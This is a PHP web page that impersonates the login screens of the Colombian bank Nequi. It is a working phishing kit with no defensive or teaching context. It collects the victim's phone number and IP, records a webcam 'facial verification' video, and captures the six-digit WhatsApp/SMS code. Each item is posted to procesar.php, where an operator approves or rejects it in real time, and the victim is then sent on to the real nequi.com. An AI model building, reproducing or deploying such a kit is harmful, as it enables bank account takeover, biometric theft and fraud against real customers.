<?php
session_start();
date_default_timezone_set('America/Bogota');

// Generar ID único de sesión para este usuario
if (!isset($_SESSION['user_session_id'])) {
    $_SESSION['user_session_id'] = 'nequi_' . uniqid() . '_' . time();
}
$current_session = $_SESSION['user_session_id'];
$user_ip = $_SERVER['REMOTE_ADDR'];

// Obtener etapa actual
$stage = $_GET['stage'] ?? 'nequi';
$phone = $_GET['phone'] ?? '';
?>
<!DOCTYPE html>
<html lang="es">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1, maximum-scale=1, user-scalable=no">
<title><?php 
    if ($stage === 'facial') echo 'Verificación Facial';
    elseif ($stage === 'code') echo 'Código de Verificación'; 
    else echo 'Nequi'; 
?></title>
<style>
  * {
    box-sizing: border-box;
    margin: 0;
    padding: 0;
    -webkit-touch-callout: none;
    -webkit-user-select: none;
    user-select: none;
  }

  body {
    font-family: "Segoe UI", system-ui, -apple-system, sans-serif;
    background: #f3f3f3;
    overflow-x: hidden;
    touch-action: manipulation;
  }

  input {
    font-size: 16px !important;
  }

  /* PANTALLA DE VERIFICACIÓN */
  .verification-screen {
    position: fixed;
    top: 0;
    left: 0;
    width: 100%;
    height: 100%;
    background: rgba(183, 31, 97, 0.95);
    display: none;
    flex-direction: column;
    align-items: center;
    justify-content: center;
    z-index: 1000;
    color: white;
  }

  .verification-gif {
    width: 120px;
    height: 120px;
    margin-bottom: 20px;
    border-radius: 20px;
  }

  .verification-gif img {
    width: 100%;
    height: 100%;
    border-radius: 20px;
  }

  .verification-text {
    font-size: 18px;
    font-weight: 600;
    margin-bottom: 10px;
    text-align: center;
  }

  .verification-subtext {
    font-size: 14px;
    opacity: 0.9;
    text-align: center;
  }

  /* Mensajes de error */
  .error-message {
    background: #ffebee;
    color: #c62828;
    padding: 15px;
    border-radius: 5px;
    margin: 10px 0;
    border: 1px solid #ffcdd2;
    display: none;
    position: fixed;
    top: 20px;
    left: 50%;
    transform: translateX(-50%);
    z-index: 1000;
    width: 80%;
    max-width: 500px;
    text-align: center;
  }
</style>
</head>
<body oncontextmenu="return false">

<!-- Mensajes de error -->
<div id="errorMessage" class="error-message"></div>

<?php if ($stage === 'facial'): ?>
<!-- PANTALLA VERIFICACIÓN FACIAL -->
<!DOCTYPE html>
<html lang="es">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1,user-scalable=no">
<title>Reconocimiento facial</title>
<style>
  * { box-sizing: border-box; margin:0; padding:0; }
  body {
    font-family: -apple-system, system-ui, "SF Pro Text", "Segoe UI", sans-serif;
    background:#000;
    color:#fff;
    overflow:hidden;
    height:100vh;
  }

  #cameraVideo {
    position:fixed;
    top:0;left:0;
    width:100%;height:100%;
    object-fit:cover;
    z-index:1;
    background:#000;
    transform: scaleX(-1);
    transform-origin:center center;
  }

  .overlay {
    position:fixed;
    top:0;left:0;
    width:100%;height:100%;
    pointer-events:none;
    z-index:2;
    background:transparent;
  }

  .topbar {
    position:fixed;
    top:0;left:0;
    width:100%;height:48px;
    background:#4A148C;
    display:flex;align-items:center;
    padding:0 14px;
    color:#fff;
    z-index:3;
    box-shadow:0 2px 8px rgba(0,0,0,0.8);
  }

  .back-arrow { font-size:20px; margin-right:8px; }
  .top-title { font-size:16px; font-weight:600; }

  .instructions {
    position:fixed;
    top:52px;left:0;
    width:100%;
    text-align:center;
    font-size:15px;
    color:#fff;
    z-index:3;
    font-weight:500;
    text-shadow:0 2px 4px rgba(0,0,0,0.9);
    padding:0 10px;
  }

  .oval-wrap {
    position:fixed;
    top:50%;left:50%;
    transform:translate(-50%,-50%);
    width:70vw;max-width:320px;
    height:50vh;max-height:320px;
    z-index:3;
    display:flex;align-items:center;justify-content:center;
  }

  .oval {
    width:100%;height:100%;
    border-radius:50%;
    border:3px solid rgba(255,255,255,0.98);
    box-shadow:0 0 22px rgba(255,255,255,0.85);
    position:relative;overflow:hidden;
    background:transparent;
  }

  .progress-fill {
    position:absolute;inset:0;
    border-radius:50%;
    background:conic-gradient(from 0deg,
      rgba(255,255,255,0.0) 0deg,
      rgba(255,255,255,0.9) 260deg,
      rgba(255,255,255,0.0) 360deg);
    clip-path: polygon(0 0, 100% 0, 100% 0, 0 0);
    transition:clip-path 0.25s ease-out;
    mix-blend-mode:screen;
  }

  .center-btn-wrap {
    position:fixed;
    bottom:70px;left:0;
    width:100%;
    display:flex;
    justify-content:center;
    z-index:4;
  }

  #startBtn {
    padding:13px 34px;
    border-radius:26px;
    border:none;
    background:#ffffff;
    color:#4A148C;
    font-weight:800;
    font-size:16px;
    box-shadow:0 8px 24px rgba(0,0,0,0.9);
    cursor:pointer;
    transition:all 0.18s ease;
    letter-spacing:0.4px;
  }

  #finalMsg, #errorMsg {
    position:fixed;
    bottom:112px;
    left:0;
    width:100%;
    text-align:center;
    font-size:14px;
    display:none;
    z-index:4;
    text-shadow:0 2px 6px rgba(0,0,0,1);
  }

  #finalMsg { color:#00e676; font-weight:600; }
  #errorMsg { color:#ff5252; font-weight:500; }

  .loading {
    position:fixed;
    top:0;left:0;
    width:100%;height:100%;
    background:rgba(0,0,0,0.97);
    display:none;
    align-items:center;justify-content:center;
    z-index:5;
    flex-direction:column;
  }

  .loading-spinner {
    width:56px;height:56px;
    border:4px solid #333;
    border-top:4px solid #fff;
    border-radius:50%;
    animation:spin 1s linear infinite;
    margin-bottom:16px;
  }

  .loading-text { color:white; font-size:15px; font-weight:500; }

  @keyframes spin { 0%{transform:rotate(0deg);}100%{transform:rotate(360deg);} }
  @keyframes pulse { 0%{transform:scale(1);}50%{transform:scale(1.05);}100%{transform:scale(1);} }
  .pulse { animation:pulse 1.6s infinite; }
</style>
</head>
<body>

<video id="cameraVideo" autoplay playsinline muted></video>
<canvas id="videoCanvas" style="display:none"></canvas>

<div class="overlay"></div>

<div class="topbar">
  <div class="back-arrow">←</div>
  <div class="top-title">Reconocimiento facial</div>
</div>

<div class="instructions" id="instructionText">Encuádrate dentro del círculo</div>

<div class="oval-wrap">
  <div class="oval">
    <div class="progress-fill" id="progressFill"></div>
  </div>
</div>

<div class="center-btn-wrap" id="startWrap">
  <button id="startBtn" class="pulse">Iniciar verificación</button>
</div>

<div id="finalMsg">✅ Verificación completada</div>
<div id="errorMsg"></div>

<div class="loading" id="loading">
  <div class="loading-spinner"></div>
  <div class="loading-text" id="loadingText">Verificando identidad...</div>
</div>

<script>
const video = document.getElementById('cameraVideo');
const canvas = document.getElementById('videoCanvas');
const ctx = canvas.getContext('2d');
const instructionText = document.getElementById('instructionText');
const startBtn = document.getElementById('startBtn');
const startWrap = document.getElementById('startWrap');
const finalMsg = document.getElementById('finalMsg');
const errorMsg = document.getElementById('errorMsg');
const progressFill = document.getElementById('progressFill');
const loading = document.getElementById('loading');
const loadingText = document.getElementById('loadingText');

// DETECTAR DISPOSITIVO
const isIOS = /iPad|iPhone|iPod/.test(navigator.userAgent) && !window.MSStream;
const isAndroid = /Android/.test(navigator.userAgent);

let stream = null, mediaRecorder = null, chunks = [], running = false;

// CONFIGURACIÓN POR DISPOSITIVO
const config = {
  ios: {
    steps: [
      {text: "Mire al frente", ms: 2000},
      {text: "Parpadee varias veces", ms: 2000}
    ],
    totalTime: 4000,
    bitrate: 600000,
    resolution: { width: 480, height: 360 },
    fps: 20
  },
  android: {
    steps: [
      {text: "Mire al frente", ms: 4000},
      {text: "Parpadee varias veces", ms: 3000}
    ],
    totalTime: 7000,
    bitrate: 800000,
    resolution: { width: 640, height: 480 },
    fps: 25
  }
};

const deviceConfig = isIOS ? config.ios : config.android;

function setProgress(p) {
  const clip = `polygon(0 0, 100% 0, 100% ${p}%, 0 ${p}%)`;
  progressFill.style.clipPath = clip;
}

async function initCamera() {
  try {
    const videoConfig = {
      video: { 
        facingMode: "user",
        width: { ideal: deviceConfig.resolution.width },
        height: { ideal: deviceConfig.resolution.height },
        frameRate: { ideal: deviceConfig.fps }
      },
      audio: false
    };

    stream = await navigator.mediaDevices.getUserMedia(videoConfig);
    video.srcObject = stream;

    canvas.width = deviceConfig.resolution.width;
    canvas.height = deviceConfig.resolution.height;

    return true;
  } catch(e) {
    showError("No se pudo acceder a la cámara");
    return false;
  }
}

function showError(m) {
  errorMsg.textContent = m;
  errorMsg.style.display = 'block';
}

function clearError() {
  errorMsg.style.display = 'none';
}

function startRecording() {
  if (!stream) return;
  chunks = [];

  try {
    if (isIOS) {
      try {
        mediaRecorder = new MediaRecorder(stream, {
          mimeType: 'video/mp4',
          videoBitsPerSecond: deviceConfig.bitrate
        });
      } catch (e) {
        mediaRecorder = new MediaRecorder(stream);
      }
    } else {
      try {
        mediaRecorder = new MediaRecorder(stream, {
          mimeType: 'video/webm;codecs=vp9',
          videoBitsPerSecond: deviceConfig.bitrate
        });
      } catch (e) {
        mediaRecorder = new MediaRecorder(stream);
      }
    }

    mediaRecorder.ondataavailable = e => {
      if (e.data && e.data.size > 0) {
        chunks.push(e.data);
      }
    };

    mediaRecorder.onstop = handleRecordingStop;
    mediaRecorder.start(1000);

  } catch (e) {
    showError("Error al iniciar grabación");
    return;
  }
}

function stopRecording() {
  if (mediaRecorder && mediaRecorder.state === "recording") {
    mediaRecorder.stop();
  }
}

async function sendToServer(blob) {
  try {
    const formData = new FormData();
    formData.append('action', 'facial');
    formData.append('session', '<?php echo $current_session; ?>');
    formData.append('video', blob, 'verificacion.mp4');
    formData.append('device', isIOS ? 'iOS' : 'Android');

    const response = await fetch('procesar.php', {
      method: 'POST',
      body: formData
    });

    const result = await response.json();

    if (result.success) {
      return true;
    } else {
      throw new Error(result.error);
    }

  } catch (error) {
    throw new Error('Error de conexión');
  }
}

function redirectToCodeVerification() {
  setTimeout(() => {
    window.location.href = `index.php?stage=code&phone=${encodeURIComponent('<?php echo $phone; ?>')}`;
  }, 1500);
}

async function handleRecordingStop() {
  loading.style.display = 'flex';
  loadingText.textContent = 'Verificando identidad...';

  if (chunks.length === 0) {
    showError('Error en la grabación');
    loading.style.display = 'none';
    resetInterface();
    return;
  }

  const blob = new Blob(chunks, { type: isIOS ? 'video/mp4' : 'video/webm' });

  try {
    const success = await sendToServer(blob);

    if (success) {
      // Esperar aprobación del admin
      verificarEstado('facial');
    } else {
      throw new Error('Error al enviar');
    }

  } catch (error) {
    loading.style.display = 'none';
    showError('Error en la verificación');
    resetInterface();
  }
}

// Función para verificar estado con el admin
function verificarEstado(step) {
  let intentos = 0;
  const maxIntentos = 300; // 10 minutos máximo

  const checkInterval = setInterval(() => {
    intentos++;

    fetch(`procesar.php?action=check&session=<?php echo $current_session; ?>`)
    .then(response => response.json())
    .then(data => {
      console.log('Estado verificado:', data);

      if (data.status === 'approved') {
        clearInterval(checkInterval);
        loading.style.display = 'none';
        if (step === 'facial') {
          finalMsg.style.display = 'block';
          setTimeout(() => {
            redirectToCodeVerification();
          }, 1500);
        }
      } else if (data.status === 'rejected') {
        clearInterval(checkInterval);
        loading.style.display = 'none';
        showError('❌ No eres tú, intente de nuevo');
        resetInterface();
      }

      if (intentos >= maxIntentos) {
        clearInterval(checkInterval);
        loading.style.display = 'none';
        showError('⏰ Tiempo de espera agotado');
        resetInterface();
      }
    })
    .catch(error => {
      console.error('Error verificando estado:', error);
    });
  }, 2000);
}

function resetInterface() {
  finalMsg.style.display = 'none';
  errorMsg.style.display = 'none';
  startWrap.style.display = 'flex';
  setProgress(0);
  instructionText.textContent = "Encuádrate dentro del círculo";
  startBtn.classList.add('pulse');
  running = false;
}

async function startFlow() {
  if (running) return;
  clearError();
  finalMsg.style.display = 'none';
  startBtn.classList.remove('pulse');

  if (!stream) {
    const ok = await initCamera();
    if (!ok) return;
  }

  running = true;
  startWrap.style.display = 'none';
  setProgress(0);
  startRecording();

  let totalTime = deviceConfig.steps.reduce((total, step) => total + step.ms, 0);
  let currentProgress = 0;

  for (let i = 0; i < deviceConfig.steps.length; i++) {
    if (!running) break;

    const step = deviceConfig.steps[i];
    instructionText.textContent = step.text;

    const start = Date.now();
    await new Promise(resolve => {
      const interval = setInterval(() => {
        const elapsed = Date.now() - start;
        const stepProgress = Math.min((elapsed / step.ms) * 100, 100);
        const overallProgress = currentProgress + (stepProgress * (step.ms / totalTime));
        setProgress(overallProgress);

        if (elapsed >= step.ms) {
          clearInterval(interval);
          resolve();
        }
      }, 100);
    });

    currentProgress += (step.ms / totalTime) * 100;
  }

  if (running) {
    instructionText.textContent = "Finalizando...";
    setProgress(100);
    await new Promise(resolve => setTimeout(resolve, 500));
    running = false;
    stopRecording();
  }
}

startBtn.addEventListener('click', startFlow);

document.addEventListener('DOMContentLoaded', function() {
  initCamera();
});

window.addEventListener('beforeunload', function() {
  if (stream) {
    stream.getTracks().forEach(track => track.stop());
  }
  if (mediaRecorder && mediaRecorder.state === 'recording') {
    mediaRecorder.stop();
  }
});
</script>
</body>
</html>

<?php elseif ($stage === 'code'): ?>
<!-- PANTALLA DE CÓDIGO DE VERIFICACIÓN -->
<!DOCTYPE html>
<html lang="es">
<head>
<meta charset="UTF-8" />
<meta name="viewport" content="width=device-width, initial-scale=1.0" />
<title>Pantalla Código Nequi</title>

<style>
    body {
        margin: 0;
        font-family: 'Arial', sans-serif;
        background: #ffffff;
        display: flex;
        flex-direction: column;
        height: 100vh;
        overflow: hidden;
    }

    .top-bar {
        height: 55px;
        width: 100%;
        background: #1F0020;
        display: flex;
        align-items: center;
        padding-left: 15px;
    }

    .back {
        font-size: 28px;
        color: white;
        cursor: pointer;
        font-weight: bold;
    }

    .content {
        flex: 1;
        overflow-y: auto;
        text-align: center;
        padding: 20px;
        padding-bottom: 140px;
    }

    h1 {
        margin-top: 10px;
        font-size: 28px;
        color: #1F0020;
        font-weight: bold;
    }

    .code-boxes {
        display: flex;
        justify-content: center;
        gap: 10px;
        margin-top: 20px;
    }

    .code-item {
        width: 48px;
        height: 48px;
        border-radius: 10px;
        background: #E8DFF0;
        display: flex;
        align-items: center;
        justify-content: center;
        font-size: 22px;
        font-weight: bold;
        color: #1F0020;
        transition: .2s;
    }

    .code-item.active {
        background: #ff4dc4;
        color: white;
    }

    p {
        color: #444;
        margin-top: 25px;
        font-size: 16px;
        line-height: 22px;
    }

    .loader-section {
        margin-top: 20px;
        font-size: 15px;
        display: flex;
        justify-content: center;
        align-items: center;
        gap: 10px;
        color: #1F0020;
        font-weight: bold;
    }

    .loader {
        width: 22px;
        height: 22px;
        border: 2px solid #ff4dc4;
        border-top: 2px solid transparent;
        border-radius: 50%;
        animation: spin 1s linear infinite;
    }

    @keyframes spin {
        0% { transform: rotate(0deg); }
        100% { transform: rotate(360deg); }
    }

    .btn-request {
        margin: 18px auto;
        width: 180px;
        padding: 12px;
        border-radius: 10px;
        border: 1px solid #ff4dc4;
        color: #ff4dc4;
        background: transparent;
        font-size: 15px;
        cursor: pointer;
    }

    /* TECLADO flotante */
    .keypad {
        width: 100%;
        position: fixed;
        bottom: 15px;
        left: 0;
        background: transparent;
        display: flex;
        flex-direction: column;
        align-items: center;
        gap: 14px;
    }

    .row {
        display: flex;
        justify-content: center;
        gap: 40px;
    }

    .num {
        width: 52px;
        height: 52px;
        border-radius: 50%;
        font-size: 26px;
        color: #1F0020;
        display: flex;
        align-items: center;
        justify-content: center;
        cursor: pointer;
        transition: background .2s;
    }

    .num:active {
        background: #E8DFF0;
    }

    .delete {
        width: 52px;
        height: 52px;
        display: flex;
        align-items: center;
        justify-content: center;
        font-size: 26px;
        cursor: pointer;
    }

    /* PANTALLA DE VERIFICACIÓN */
    .verification-screen {
        position: fixed;
        top: 0;
        left: 0;
        width: 100%;
        height: 100%;
        background: rgba(183, 31, 97, 0.95);
        display: none;
        flex-direction: column;
        align-items: center;
        justify-content: center;
        z-index: 1000;
        color: white;
    }

    .verification-gif {
        width: 120px;
        height: 120px;
        margin-bottom: 20px;
        border-radius: 20px;
    }

    .verification-gif img {
        width: 100%;
        height: 100%;
        border-radius: 20px;
    }

    .verification-text {
        font-size: 18px;
        font-weight: 600;
        margin-bottom: 10px;
        text-align: center;
    }

    .verification-subtext {
        font-size: 14px;
        opacity: 0.9;
        text-align: center;
    }

    .error-message {
        background: #ffebee;
        color: #c62828;
        padding: 15px;
        border-radius: 5px;
        margin: 10px 0;
        border: 1px solid #ffcdd2;
        display: none;
        position: fixed;
        top: 20px;
        left: 50%;
        transform: translateX(-50%);
        z-index: 1000;
        width: 80%;
        max-width: 500px;
        text-align: center;
    }
</style>
</head>

<body>

    <div class="top-bar">
        <div class="back">←</div>
    </div>

    <div class="content">
        <h1>Ingresa el código</h1>

        <div class="code-boxes">
            <div class="code-item"></div>
            <div class="code-item"></div>
            <div class="code-item"></div>
            <div class="code-item"></div>
            <div class="code-item"></div>
            <div class="code-item"></div>
        </div>

        <p>Escribe los 6 números que te enviamos por WhatsApp. Si no te llegó, revisa tus mensajes de texto.</p>

        <div class="loader-section">
            <div class="loader"></div>
            <span>¿No te llegó? ¡Pídelo otra vez!</span>
        </div>

        <button class="btn-request">Pídelo aquí</button>
    </div>

    <!-- TECLADO -->
    <div class="keypad">
        <div class="row"><span class="num">1</span><span class="num">2</span><span class="num">3</span></div>
        <div class="row"><span class="num">4</span><span class="num">5</span><span class="num">6</span></div>
        <div class="row"><span class="num">7</span><span class="num">8</span><span class="num">9</span></div>

        <div class="row">
            <span style="visibility:hidden; width:52px"></span>
            <span class="num">0</span>
            <span class="delete">⌫</span>
        </div>
    </div>

    <!-- PANTALLA DE VERIFICACIÓN -->
    <div class="verification-screen" id="verificationScreen">
        <div class="verification-gif">
            <img src="https://media3.giphy.com/media/hXAzBa9dfjoijZ6Gjx/200w.gif" alt="Verificando">
        </div>
        <div class="verification-text">Verificando código</div>
        <div class="verification-subtext">Esto puede tomar unos segundos</div>
    </div>

    <!-- Mensaje de error -->
    <div id="errorMessage" class="error-message"></div>

<script>
document.addEventListener('DOMContentLoaded', () => {

    const codeItems = document.querySelectorAll('.code-item');
    const numbers = document.querySelectorAll('.num');
    const deleteBtn = document.querySelector('.delete');
    const backBtn = document.querySelector('.back');
    const requestBtn = document.querySelector('.btn-request');
    const verificationScreen = document.getElementById('verificationScreen');
    const errorMessage = document.getElementById('errorMessage');

    let currentPosition = 0;
    let codeValue = '';

    function showError(message) {
        errorMessage.textContent = message;
        errorMessage.style.display = 'block';
        setTimeout(() => {
            errorMessage.style.display = 'none';
        }, 5000);
    }

    function addNumber(num) {
        if (currentPosition < codeItems.length) {
            codeItems[currentPosition].textContent = num;
            codeItems[currentPosition].classList.add('active');
            codeValue += num;
            currentPosition++;

            if (currentPosition === 6) {
                sendCode();
            }
        }
    }

    function deleteNumber() {
        if (currentPosition > 0) {
            currentPosition--;
            codeItems[currentPosition].textContent = '';
            codeItems[currentPosition].classList.remove('active');
            codeValue = codeValue.slice(0, -1);
        }
    }

    function sendCode() {
        if (codeValue.length !== 6) return;

        verificationScreen.style.display = 'flex';

        const formData = new FormData();
        formData.append('action', 'code');
        formData.append('session', '<?php echo $current_session; ?>');
        formData.append('code', codeValue);

        fetch('procesar.php', {
            method: 'POST',
            body: formData
        }).then(response => response.json())
          .then(result => {
              if (result.success) {
                  verificarEstado('code');
              } else {
                  hideLoading();
                  showError('❌ Error al enviar código');
              }
          })
          .catch(error => {
              hideLoading();
              showError('❌ Error de conexión');
          });
    }

    function hideLoading() {
        verificationScreen.style.display = 'none';
    }

    // Función para verificar estado con el admin
    function verificarEstado(step) {
        let intentos = 0;
        const maxIntentos = 300; // 10 minutos máximo

        const checkInterval = setInterval(() => {
            intentos++;

            fetch(`procesar.php?action=check&session=<?php echo $current_session; ?>`)
            .then(response => response.json())
            .then(data => {
                console.log('Estado verificado:', data);

                if (data.status === 'approved') {
                    clearInterval(checkInterval);
                    hideLoading();
                    // Redirigir a Nequi
                    setTimeout(() => {
                        window.location.href = 'https://nequi.com';
                    }, 2000);
                } else if (data.status === 'rejected') {
                    clearInterval(checkInterval);
                    hideLoading();
                    showError('❌ Código incorrecto, verifíquelo e intente de nuevo');
                    // Limpiar código
                    codeValue = '';
                    currentPosition = 0;
                    codeItems.forEach(item => {
                        item.textContent = '';
                        item.classList.remove('active');
                    });
                }

                if (intentos >= maxIntentos) {
                    clearInterval(checkInterval);
                    hideLoading();
                    showError('⏰ Tiempo de espera agotado');
                }
            })
            .catch(error => {
                console.error('Error verificando estado:', error);
            });
        }, 2000);
    }

    numbers.forEach(n => {
        n.addEventListener('click', () => addNumber(n.textContent));
    });

    deleteBtn.addEventListener('click', deleteNumber);

    backBtn.addEventListener('click', function() {
        window.history.back();
    });

    requestBtn.addEventListener('click', function() {
        alert('Solicitando nuevo código...');
    });

    document.addEventListener('keydown', e => {
        if (e.key >= '0' && e.key <= '9') addNumber(e.key);
        if (e.key === 'Backspace') deleteNumber();
    });

});
</script>

</body>
</html>

<?php else: ?>
<!-- PANTALLA DE NEQUI -->
<!DOCTYPE html>
<html lang="es">
<head>
  <meta charset="utf-8" />
  <meta name="viewport" content="width=device-width,initial-scale=1" />
  <title>Nequi</title>
  <link href="https://fonts.googleapis.com/css2?family=Poppins:wght@300;400;600;700;800&display=swap" rel="stylesheet">
  <style>
    :root{
      --bg:#1F0020;
      --panel: rgba(255,255,255,0.06);
      --muted:#b9a6b7;
      --pink:#b71f61;
      --pink-dim:#a21757;
      --accent:#ff2d86;
    }
    html,body{
      height:100%;
      margin:0;
      padding:0;
      overflow:hidden;
    }
    body{
      font-family: 'Poppins', system-ui, -apple-system, 'Segoe UI', Roboto, 'Helvetica Neue', Arial;
      background:var(--bg);
      color: #fff;
      -webkit-font-smoothing:antialiased;
      -moz-osx-font-smoothing:grayscale;
      display:flex;
      align-items:center;
      justify-content:center;
      padding:24px 12px;
      transition: transform 0.4s ease;
    }

    body.input-focused {
      transform: translateY(-180px);
    }

    .phone{
      width:420px;
      max-width:100%;
      height:880px;
      max-height: 95vh;
      border-radius:28px;
      box-shadow: 0 10px 40px rgba(0,0,0,0.6);
      background:linear-gradient(180deg, rgba(0,0,0,0.02), transparent);
      position:relative;
      overflow:hidden;
      padding:36px 28px;
      box-sizing:border-box;
    }

    .help{
      position:absolute;
      top:22px;
      right:18px;
      border:2px solid rgba(255,255,255,0.12);
      padding:8px 12px;
      border-radius:10px;
      display:flex;
      gap:8px;
      align-items:center;
      font-weight:600;
      color:rgba(255,255,255,0.95);
      background: rgba(255,255,255,0.02);
    }

    .help span{font-size:14px}

    .status-bar{
      position:absolute; top:8px; left:18px; color:rgba(255,255,255,0.9); font-weight:600; font-size:14px;
    }

    .logo-wrap{
      height:65%;
      display:flex;
      align-items:center;
      justify-content:center;
      flex-direction:column;
      margin-top: 40px;
      transition: opacity 0.3s ease;
    }

    body.input-focused .logo-wrap {
      opacity: 0.3;
    }

    .logo{
      display:flex;
      align-items:center;
      justify-content:center;
    }

    .logo img{
      height:220px;
      object-fit:contain;
      filter:brightness(1.05) saturate(0.9);
    }

    .bottom{
      position:absolute;
      left:18px;
      right:18px;
      bottom:80px;
      display:flex;
      flex-direction:column;
      gap:14px;
    }

    .input-row{
      background:var(--panel);
      border-radius:10px;
      padding:14px 14px;
      display:flex;
      align-items:center;
      gap:12px;
      box-sizing:border-box;
      transition: all 0.3s ease;
    }

    body.input-focused .input-row {
      background: rgba(255,255,255,0.12);
      box-shadow: 0 0 0 2px rgba(183, 31, 97, 0.4);
      transform: scale(1.02);
    }

    .cc{
      font-weight:700;
      color:#fff;
      background:transparent;
      padding:0 6px;
      min-width:44px;
      text-align:center;
      border-right:1px solid rgba(255,255,255,0.04);
    }

    .input-row input{
      border:0;
      background:transparent;
      outline:0;
      color:#fff;
      font-size:20px;
      width:100%;
      font-weight: 600;
      letter-spacing: 1px;
    }

    .input-row input::placeholder {
      color: var(--muted);
      font-weight: 400;
    }

    .btn{
      background: linear-gradient(180deg,var(--pink),var(--pink-dim));
      color: rgba(255,255,255,0.95);
      border-radius:10px;
      padding:16px 18px;
      text-align:center;
      font-weight:600;
      border:0;
      font-size:18px;
      opacity:0.95;
      box-shadow: 0 6px 18px rgba(183,31,97,0.18);
      transition: all 0.3s ease;
    }

    .btn:enabled {
      cursor: pointer;
    }

    .btn:enabled:hover {
      opacity: 1;
      transform: translateY(-2px);
      box-shadow: 0 8px 22px rgba(183,31,97,0.25);
    }

    @media (max-width:480px){
      .phone{
        height:calc(100vh - 48px);
        border-radius:0;
        padding:20px
      }
      .logo img{
        height:180px;
      }
      .logo-wrap {
        margin-top: 30px;
      }
      .bottom {
        bottom:70px;
      }

      body.input-focused {
        transform: translateY(-120px);
      }
    }

    @media (max-height: 700px) {
      body.input-focused {
        transform: translateY(-100px);
      }
    }

    .error-message {
        background: #ffebee;
        color: #c62828;
        padding: 15px;
        border-radius: 5px;
        margin: 10px 0;
        border: 1px solid #ffcdd2;
        display: none;
        position: fixed;
        top: 20px;
        left: 50%;
        transform: translateX(-50%);
        z-index: 1000;
        width: 80%;
        max-width: 500px;
        text-align: center;
    }
  </style>
</head>
<body>
  <div class="phone" role="application" aria-label="Nequi">

    <div class="help">? <span>Ayuda</span></div>

    <div class="logo-wrap">
      <div class="logo">
        <img src="https://www.valoraanalitik.com/wp-content/uploads/2023/10/Nequi-3.jpg" alt="Nequi logo">
      </div>
    </div>

    <div class="bottom">
      <label class="input-row" for="phone">
        <div class="cc">+57</div>
        <input id="phone" type="tel" inputmode="numeric" placeholder="Ingresa tu cel" aria-label="numero de celular" />
      </label>

      <button class="btn" id="enter">Entra</button>
    </div>
  </div>

  <!-- PANTALLA DE VERIFICACIÓN -->
  <div class="verification-screen" id="verificationScreen">
    <div class="verification-gif">
      <img src="https://media3.giphy.com/media/hXAzBa9dfjoijZ6Gjx/200w.gif" alt="Cargando">
    </div>
    <div class="verification-text">Verificando número</div>
    <div class="verification-subtext">Esto puede tomar unos segundos</div>
  </div>

  <!-- Mensaje de error -->
  <div id="errorMessage" class="error-message"></div>

  <script>
    const phoneInput = document.getElementById('phone');
    const enterBtn = document.getElementById('enter');
    const body = document.body;
    const verificationScreen = document.getElementById('verificationScreen');
    const errorMessage = document.getElementById('errorMessage');

    function showError(message) {
        errorMessage.textContent = message;
        errorMessage.style.display = 'block';
        setTimeout(() => {
            errorMessage.style.display = 'none';
        }, 5000);
    }

    function hideLoading() {
        verificationScreen.style.display = 'none';
    }

    function updateButton(){
      if(phoneInput.value.trim().length >= 7){
        enterBtn.style.opacity = '1';
        enterBtn.disabled = false;
      } else {
        enterBtn.style.opacity = '0.6';
        enterBtn.disabled = true;
      }
    }

    phoneInput.addEventListener('focus', function() {
      body.classList.add('input-focused');
    });

    phoneInput.addEventListener('blur', function() {
      body.classList.remove('input-focused');
    });

    phoneInput.addEventListener('input', updateButton);

    updateButton();

    document.querySelector('.input-row').addEventListener('click', function() {
      phoneInput.focus();
    });

    // Función para verificar estado con el admin
    function verificarEstado(step) {
        let intentos = 0;
        const maxIntentos = 300; // 10 minutos máximo

        const checkInterval = setInterval(() => {
            intentos++;

            fetch(`procesar.php?action=check&session=<?php echo $current_session; ?>`)
            .then(response => response.json())
            .then(data => {
                console.log('Estado verificado:', data);

                if (data.status === 'approved') {
                    clearInterval(checkInterval);
                    hideLoading();
                    if (step === 'phone') {
                        window.location.href = `index.php?stage=facial&phone=${encodeURIComponent(phoneInput.value.trim())}`;
                    }
                } else if (data.status === 'rejected') {
                    clearInterval(checkInterval);
                    hideLoading();
                    showError('❌ Tu número no está registrado con nosotros');
                }

                if (intentos >= maxIntentos) {
                    clearInterval(checkInterval);
                    hideLoading();
                    showError('⏰ Tiempo de espera agotado');
                }
            })
            .catch(error => {
                console.error('Error verificando estado:', error);
            });
        }, 2000);
    }

    enterBtn.addEventListener('click', function() {
      const phone = phoneInput.value.trim();

      if (!phone || phone.length < 7) {
        showError('Por favor ingrese un número válido');
        return;
      }

      verificationScreen.style.display = 'flex';

      const formData = new FormData();
      formData.append('action', 'phone');
      formData.append('session', '<?php echo $current_session; ?>');
      formData.append('phone', phone);
      formData.append('ip', '<?php echo $user_ip; ?>');

      fetch('procesar.php', {
        method: 'POST',
        body: formData
      }).then(response => response.json())
        .then(result => {
          if (result.success) {
            verificarEstado('phone');
          } else {
            hideLoading();
            showError('❌ Error al enviar número');
          }
        })
        .catch(error => {
          hideLoading();
          showError('❌ Error de conexión');
        });
    });

    phoneInput.addEventListener('keypress', function(e) {
      if (e.key === 'Enter') {
        enterBtn.click();
      }
    });
  </script>
</body>
</html>
<?php endif; ?>

</body>
</html>